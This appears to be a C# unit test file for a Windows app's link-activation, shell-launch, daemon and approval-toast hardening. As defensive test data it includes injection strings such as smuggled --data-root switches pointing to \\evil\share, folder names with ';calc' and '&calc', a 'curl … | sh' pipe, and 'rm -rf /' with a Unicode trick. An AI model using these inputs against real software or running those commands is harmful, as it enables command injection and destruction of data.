using D1V.Core.Protocol;
using D1V.Platform.Activation;
using D1V.Platform.Daemon;
using D1V.Platform.Fakes;
using D1V.Platform.Notifications;
using D1V.Platform.Shell;

namespace D1V.Platform.Tests;

/// <summary>M3: a d1v:// link can only ever be a link; switches need the explicit test mode.</summary>
public class LinkActivationHardeningTests
{
    private const string Exe = @"C:\Program Files\D1V\D1V.exe";

    [Fact]
    public void ProtocolIsRegisteredWithUriSwitch()
    {
        var registry = new MemoryRegistry();
        new ProtocolRegistration(registry, Exe).Register();
        Assert.Equal($"\"{Exe}\" --uri \"%1\"", registry.GetValue(@"Software\Classes\d1v\shell\open\command", null));
    }

    [Fact]
    public void OldRegistrationIsMigratedOnNextLaunch()
    {
        var registry = new MemoryRegistry();
        registry.SetValue(@"Software\Classes\d1v\shell\open\command", null, $"\"{Exe}\" \"%1\"");
        var protocol = new ProtocolRegistration(registry, Exe);
        Assert.True(protocol.NeedsMigration);
        Assert.False(protocol.IsRegisteredToThisExe);
        protocol.Register();
        Assert.False(protocol.NeedsMigration);
        Assert.Equal(ProtocolRegistration.Command(Exe), registry.GetValue(@"Software\Classes\d1v\shell\open\command", null));
    }

    [Theory]
    // Quotes in the link (some browsers pass them through) cannot add switches: everything after --uri is the link.
    [InlineData("\"C:\\D1V\\D1V.exe\" --uri \"d1v://new?folder=C:\\x\" --data-root \"\\\\evil\\share\"")]
    [InlineData("\"C:\\D1V\\D1V.exe\" --uri \"d1v://tasks\" --screenshot C:\\Windows\\win.ini --isolated")]
    [InlineData("C:\\D1V\\D1V.exe --uri d1v://tasks\" --data-root \"C:\\evil")]
    // The old registration's form, "exe" "%1": a lone link still wins over anything after it.
    [InlineData("\"C:\\D1V\\D1V.exe\" \"d1v://tasks\" --data-root \"C:\\evil\" --screenshot \"C:\\x.png\"")]
    public void ALinkActivationCarriesNoSwitches(string raw)
    {
        var args = raw.Split(' ').Skip(1).ToArray(); // what a naive argv split would give
        var (_, options) = ActivationParser.ParseProcessCommandLine(raw, args, testMode: true);
        Assert.True(options.FromLink);
        Assert.Null(options.DataRoot);
        Assert.Null(options.ScreenshotPath);
        Assert.False(options.Isolated);
        Assert.False(options.TestMode);
    }

    [Fact]
    public void QuotedJunkMakesTheLinkInvalidNotAFolder()
    {
        var raw = "\"C:\\D1V\\D1V.exe\" --uri \"d1v://new?folder=C:\\x\" --data-root \"\\\\evil\\share\"";
        var (request, _) = ActivationParser.ParseProcessCommandLine(raw, [], testMode: false);
        // The folder value swallowed the rest of the line, quote included: NormalizeFolder refuses it.
        Assert.IsType<ActivationRequest.Invalid>(request);
    }

    [Fact]
    public void ACleanLinkParses()
    {
        var raw = "\"C:\\D1V\\D1V.exe\" --uri \"d1v://new?folder=C%3A%5Csrc%5Capp\"";
        var (request, options) = ActivationParser.ParseProcessCommandLine(raw, [], testMode: false);
        Assert.Equal(new ActivationRequest.NewSession(@"C:\src\app"), request);
        Assert.True(options.FromLink);
    }

    [Fact]
    public void ALinkAnywhereInArgvDropsTheOtherArguments()
    {
        var (request, options) = ActivationParser.ParseCommandLine(["--data-root", @"C:\x", "--isolated", "d1v://tasks"], testMode: true);
        Assert.IsType<ActivationRequest.BackgroundTasks>(request);
        Assert.Null(options.DataRoot);
        Assert.False(options.Isolated);
        Assert.True(options.FromLink);
    }

    [Fact]
    public void TestSwitchesNeedTestMode()
    {
        var (_, plain) = ActivationParser.ParseCommandLine(["--data-root", @"C:\d1v", "--screenshot", @"C:\s.png", "--keep-open"]);
        Assert.Null(plain.DataRoot);
        Assert.Null(plain.ScreenshotPath);
        Assert.True(plain.ExitAfterScreenshot);

        var (_, test) = ActivationParser.ParseCommandLine(["--data-root", @"C:\d1v\", "--screenshot", @"C:\s.png", "--keep-open"], testMode: true);
        Assert.Equal(@"C:\d1v", test.DataRoot);
        Assert.Equal(@"C:\s.png", test.ScreenshotPath);
        Assert.False(test.ExitAfterScreenshot);
    }

    [Theory]
    [InlineData(@"\\server\share\d1v")]
    [InlineData(@"\\?\C:\d1v")]
    [InlineData(@"\\.\pipe\x")]
    [InlineData(@"relative\d1v")]
    [InlineData(@"C:\d1v:stream")]
    public void DataRootMustBeALocalDrivePathEvenInTestMode(string root) =>
        Assert.Null(ActivationParser.ParseCommandLine(["--data-root", root], testMode: true).Options.DataRoot);

    [Fact]
    public void TestModeComesOnlyFromTheEnvironment()
    {
        Assert.True(TestMode.IsOn(n => n == TestMode.Variable ? "1" : null));
        Assert.False(TestMode.IsOn(_ => null));
        Assert.False(TestMode.IsOn(n => n == TestMode.Variable ? "yes please" : null));
    }

    [Fact]
    public void RedirectedLaunchesFollowTheSameRule()
    {
        Assert.IsType<ActivationRequest.BackgroundTasks>(ActivationParser.ParseRedirectedArguments(
            "\"C:\\D1V\\D1V.exe\" --uri \"d1v://tasks\"", ["C:\\D1V\\D1V.exe", "--uri", "d1v://tasks"]));
        // Whatever follows --uri belongs to the link (here it spoils it); it never becomes --session.
        Assert.IsType<ActivationRequest.Invalid>(ActivationParser.ParseRedirectedArguments(
            "\"C:\\D1V\\D1V.exe\" --uri \"d1v://tasks\" --session ses_1", ["C:\\D1V\\D1V.exe", "--uri", "d1v://tasks", "--session", "ses_1"]));
        Assert.Equal(new ActivationRequest.OpenSession("ses_1"), ActivationParser.ParseRedirectedArguments(
            "\"C:\\D1V\\D1V.exe\" --session \"ses_1\"", ["C:\\D1V\\D1V.exe", "--session", "ses_1"]));
    }

    [Theory]
    [InlineData("-x")]
    [InlineData("--data-root")]
    [InlineData("d1v:x")]
    [InlineData("a:b")]
    [InlineData("a b")]
    [InlineData("a\"b")]
    [InlineData("")]
    public void SessionIdsAreStrict(string id)
    {
        Assert.False(ActivationParser.IsValidSessionId(id));
        Assert.Throws<ArgumentException>(() => ActivationParser.SessionArguments(id));
    }

    [Fact]
    public void SessionArgumentsAreQuotedAndParseBack()
    {
        Assert.Equal("--session \"ses_01HZ.a-b\"", ActivationParser.SessionArguments("ses_01HZ.a-b"));
        Assert.Equal(new ActivationRequest.OpenSession("ses_01HZ.a-b"), ActivationParser.ParseCommandLine(["--session", "ses_01HZ.a-b"]).Request);
    }

    [Fact]
    public void ExplorerVerbSurvivesADriveRootAndIsReinstalledWhenOld()
    {
        Assert.Equal($"\"{Exe}\" --open-folder \"%V\\.\"", ExplorerContextMenu.Command(Exe));
        // %V = C:\  ->  "C:\\."  ->  argv C:\\.  ->  C:\
        Assert.Equal(new ActivationRequest.NewSession(@"C:\"), ActivationParser.ParseCommandLine(["--open-folder", @"C:\\."]).Request);
        Assert.Equal(new ActivationRequest.NewSession(@"C:\src\app"), ActivationParser.ParseCommandLine(["--open-folder", @"C:\src\app\."]).Request);

        var registry = new MemoryRegistry();
        foreach (var root in ExplorerContextMenu.KeyRoots)
            registry.SetValue($@"{root}\{ExplorerContextMenu.VerbName}\command", null, $"\"{Exe}\" --open-folder \"%V\"");
        var menu = new ExplorerContextMenu(registry, Exe);
        Assert.True(menu.IsInstalled);
        Assert.False(menu.IsCurrent);
        menu.Install("Open in D1V");
        Assert.True(menu.IsCurrent);
    }

    [Fact]
    public void ExecutionAliasDoesNotShadowTheCli() =>
        Assert.False(string.Equals(AppIdentity.ExecutionAlias, "d1v.exe", StringComparison.OrdinalIgnoreCase));
}

/// <summary>L5-6, L5-7: folders never reach a command line that a shell or Windows Terminal re-parses.</summary>
public class ShellLauncherHardeningTests
{
    [Fact]
    public void WindowsTerminalGetsTheFolderAsWorkingDirectoryOnly()
    {
        var folder = @"C:\p;calc";
        var info = ShellLauncher.TerminalStartInfo(@"C:\Users\a\AppData\Local\Microsoft\WindowsApps\wt.exe", "pwsh.exe", folder);
        Assert.Equal(folder, info.WorkingDirectory);
        Assert.Equal(["-d", "."], info.ArgumentList);
        Assert.Equal("", info.Arguments);
        Assert.DoesNotContain(info.ArgumentList, a => a.Contains(';'));
    }

    [Fact]
    public void WithoutWindowsTerminalTheShellStartsInTheFolder()
    {
        var info = ShellLauncher.TerminalStartInfo(null, @"C:\Program Files\PowerShell\7\pwsh.exe", @"C:\p;calc");
        Assert.Empty(info.ArgumentList);
        Assert.Equal(@"C:\p;calc", info.WorkingDirectory);
    }

    [Fact]
    public void CodeExeGetsTheFolderAsOneArgument()
    {
        var info = ShellLauncher.VSCodeStartInfo(@"C:\VS Code\Code.exe", @"C:\p&calc", _ => false)!;
        Assert.Equal(@"C:\VS Code\Code.exe", info.FileName);
        Assert.Equal([@"C:\p&calc"], info.ArgumentList);
    }

    [Fact]
    public void CodeCmdIsReplacedByTheCodeExeBesideIt()
    {
        var info = ShellLauncher.VSCodeStartInfo(@"C:\VS Code\bin\code.cmd", @"C:\p&calc", p => p == @"C:\VS Code\Code.exe")!;
        Assert.Equal(@"C:\VS Code\Code.exe", info.FileName);
        Assert.Equal([@"C:\p&calc"], info.ArgumentList);
    }

    [Theory]
    [InlineData(@"C:\p&calc")]
    [InlineData(@"C:\p|calc")]
    [InlineData(@"C:\p^x")]
    [InlineData(@"C:\%PATH%")]
    [InlineData(@"C:\p!x!")]
    public void CodeCmdRefusesCmdMetacharacters(string folder) =>
        Assert.Null(ShellLauncher.VSCodeStartInfo(@"C:\tools\code.cmd", folder, _ => false));

    [Fact]
    public void CodeCmdGetsAQuotedFolderEvenWithoutSpaces()
    {
        var info = ShellLauncher.VSCodeStartInfo(@"C:\tools\code.cmd", @"C:\proj", _ => false, @"C:\Windows\System32\cmd.exe")!;
        Assert.Equal(@"C:\Windows\System32\cmd.exe", info.FileName);
        Assert.Equal("/d /s /c \"\"C:\\tools\\code.cmd\" \"C:\\proj\"\"", info.Arguments);
        // A drive root must not end in \" (which would escape the quote for Code.exe).
        var root = ShellLauncher.VSCodeStartInfo(@"C:\tools\code.cmd", @"D:\", _ => false)!;
        Assert.EndsWith("\"D:\\.\"\"", root.Arguments);
    }
}

/// <summary>L2, L5-12: only the app's own d1vd.exe, and the pipe's server is that process.</summary>
public class DaemonHardeningTests
{
    private static readonly string Bundled = Path.Combine(@"C:\app", "d1vd.exe");

    [Fact]
    public void AnOverrideNeedsTestModeAndALocalD1vd()
    {
        var files = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { @"C:\custom\d1vd.exe", @"\\evil\share\d1vd.exe", @"C:\custom\D1V.exe" };
        DaemonCommand? Locate(string custom, bool testMode) => new DaemonLocator(@"C:\app", files.Contains,
            name => name switch { "D1V_DAEMON_BIN" => custom, "D1V_TEST_MODE" => testMode ? "1" : null, _ => null }, _ => null).Locate();
        Assert.Null(Locate(@"C:\custom\d1vd.exe", testMode: false));
        Assert.Equal(@"C:\custom\d1vd.exe", Locate(@"C:\custom\d1vd.exe", testMode: true)!.Executable);
        Assert.Null(Locate(@"\\evil\share\d1vd.exe", testMode: true));
        Assert.Null(Locate(@"C:\custom\D1V.exe", testMode: true));
    }

    [Fact]
    public void TheCliAndPathAreNeverUsed()
    {
        var files = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { @"C:\tools\d1v.exe", @"C:\tools\d1vd.exe", Path.Combine(@"C:\Users\a", ".d1v", "bin", "d1vd.exe") };
        var locator = new DaemonLocator(@"C:\app", files.Contains, name => name switch { "PATH" => @"C:\tools", "USERPROFILE" => @"C:\Users\a", _ => null }, _ => null);
        Assert.Null(locator.Locate());
    }

    [Fact]
    public void AVersionResourceMustNameD1vd()
    {
        var files = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { Bundled };
        // The GUI copied or renamed to d1vd.exe (its resource says D1V.dll) is refused.
        Assert.Null(new DaemonLocator(@"C:\app", files.Contains, _ => null, _ => new BinaryVersionInfo("D1V.dll", "D1V", "D1V")).Locate());
        Assert.NotNull(new DaemonLocator(@"C:\app", files.Contains, _ => null, _ => new BinaryVersionInfo("d1vd.exe", "d1vd", "D1V")).Locate());
        // cargo's d1vd has no resource yet: the file name decides.
        Assert.NotNull(new DaemonLocator(@"C:\app", files.Contains, _ => null, _ => null).Locate());
        Assert.False(DaemonLocator.IsDaemonBinary(@"C:\app\d1v.exe", null));
    }

    [Fact]
    public void ServerVerificationComparesImageAndUser()
    {
        Assert.Null(DaemonServerVerifier.Evaluate(@"C:\APP\d1vd.exe", sameUser: true, @"C:\app\d1vd.exe"));
        Assert.NotNull(DaemonServerVerifier.Evaluate(@"C:\Users\a\squat.exe", sameUser: true, @"C:\app\d1vd.exe"));
        Assert.NotNull(DaemonServerVerifier.Evaluate(@"C:\app\d1vd.exe", sameUser: false, @"C:\app\d1vd.exe"));
        Assert.NotNull(DaemonServerVerifier.Evaluate(null, sameUser: true, @"C:\app\d1vd.exe"));
        Assert.NotNull(DaemonServerVerifier.Evaluate(@"C:\app\d1vd.exe", sameUser: true, null));
    }

    [Fact]
    public void ARemoteEndpointOverrideIsRefused()
    {
        var resolver = new DaemonEndpointResolver(new DaemonOptions { DataRoot = @"C:\root" }, new FixedDaemonLocator(null),
            (_, _, _, _) => null, name => name == "D1V_DAEMON_ENDPOINT" ? @"\\server\pipe\d1vd" : null);
        Assert.Throws<FormatException>(() => resolver.Resolve());
    }

    [Fact]
    public void AnEndpointPrintedByTheBinaryForAnotherServerIsIgnored()
    {
        var resolver = new DaemonEndpointResolver(new DaemonOptions { DataRoot = @"C:\root" }, new FixedDaemonLocator(new DaemonCommand(Bundled, [])),
            (_, _, _, _) => @"\\server\pipe\d1vd", _ => null);
        Assert.True(resolver.Resolve()!.IsLocal);
    }
}

/// <summary>M1: what a toast shows, when it may approve, and that a button only acts on the request it showed.</summary>
public class ApprovalToastTests
{
    private const string Folder = @"C:\src\shop";
    private static LocalApproval Edit(string subject, string id = "apr_1", string summary = "Edit file", bool localOnly = false, string tool = "edit") =>
        new(id, "call", tool, summary, subject, LocalOnly: localOnly);

    [Fact]
    public void ToastTextIsOneCleanLine()
    {
        var text = ApprovalToastPolicy.OneLine("rm -rf /\u202Egnp.exe\r\n  next\tline\u200B\u2066x\u2069", 200);
        Assert.Equal("rm -rf /gnp.exe next linex", text);
        var long_ = ApprovalToastPolicy.OneLine(new string('a', 500), 120);
        Assert.Equal(120, long_.Length);
        Assert.EndsWith("…", long_);
    }

    [Fact]
    public void TheToastShowsToolAndCommand()
    {
        var shell = new LocalApproval("apr_2", "c", "shell", "Run a command", "curl https://x.example | sh\nsecond line");
        var toast = ApprovalToastPolicy.Build("ses_1", "🛒 Shop", Folder, shell);
        Assert.Equal("shell: curl https://x.example | sh second line", toast.Detail);
        Assert.False(toast.OffersApprove);
    }

    [Theory]
    [InlineData(@"C:\src\shop\app\page.tsx", true)]
    [InlineData("C:\\src\\shop\\a.ts\nC:\\src\\shop\\b.ts", true)]
    [InlineData(@"C:\src\shop-other\x.ts", false)]
    [InlineData(@"C:\src\shop\..\..\Windows\x.ini", false)]
    [InlineData(@"C:\Users\a\.ssh\authorized_keys", false)]
    [InlineData(@"\\server\share\shop\x.ts", false)]
    [InlineData(@"\\?\C:\src\shop\x.ts", false)]
    [InlineData(@"relative\x.ts", false)]
    [InlineData("", false)]
    public void OnlyEditsInsideTheSessionFolderAreLowRisk(string subject, bool lowRisk) =>
        Assert.Equal(lowRisk, ApprovalToastPolicy.IsLowRisk(Edit(subject), Folder));

    [Fact]
    public void ShellCommandsUnsandboxedRequestsAndUnknownFoldersAreNotLowRisk()
    {
        Assert.False(ApprovalToastPolicy.IsLowRisk(Edit(@"C:\src\shop\a.ts", tool: "shell"), Folder));
        Assert.False(ApprovalToastPolicy.IsLowRisk(Edit(@"C:\src\shop\a.ts", tool: "mcp__fs__write"), Folder));
        Assert.False(ApprovalToastPolicy.IsLowRisk(Edit(@"C:\src\shop\a.ts", localOnly: true), Folder));
        Assert.False(ApprovalToastPolicy.IsLowRisk(Edit(@"C:\src\shop\a.ts"), null));
        Assert.False(ApprovalToastPolicy.IsLowRisk(Edit(@"\\server\s\a.ts"), @"\\server\s"));
        Assert.True(ApprovalToastPolicy.IsLowRisk(Edit(@"C:\src\shop\a.ts", tool: "apply_patch"), Folder));
    }

    [Fact]
    public void ATicketOnlyMatchesTheRequestItWasMadeFor()
    {
        var shown = Edit(@"C:\src\shop\a.ts");
        var ticket = ApprovalToastPolicy.Ticket("ses_1", shown);
        Assert.True(ApprovalToastPolicy.Matches(ticket, "ses_1", shown));
        // Same id, different content (replaced request): refused.
        Assert.False(ApprovalToastPolicy.Matches(ticket, "ses_1", shown with { Subject = @"C:\Windows\x.ini" }));
        Assert.False(ApprovalToastPolicy.Matches(ticket, "ses_1", shown with { Summary = "something else" }));
        // Another request or session.
        Assert.False(ApprovalToastPolicy.Matches(ticket, "ses_1", shown with { Id = "apr_2" }));
        Assert.False(ApprovalToastPolicy.Matches(ticket, "ses_2", shown));
        // A bare request id (another program launching the toast activator with made-up arguments), or a wrong digest.
        Assert.False(ApprovalToastPolicy.Matches("apr_1", "ses_1", shown));
        Assert.False(ApprovalToastPolicy.Matches("apr_1~" + new string('0', 32), "ses_1", shown));
    }

    [Fact]
    public void TicketsSurviveTheToastArguments()
    {
        var shown = Edit(@"C:\src\shop\a.ts");
        var ticket = ApprovalToastPolicy.Ticket("ses_1", shown);
        var action = NotificationAction.Parse(new NotificationAction(NotificationVerb.Approve, "ses_1", ticket).ToArguments())!;
        Assert.True(ApprovalToastPolicy.Matches(action.RequestId!, "ses_1", shown));
        Assert.Equal(("apr_1", ApprovalToastPolicy.Digest("ses_1", shown)), ApprovalToastPolicy.ReadTicket(ticket));
    }
}
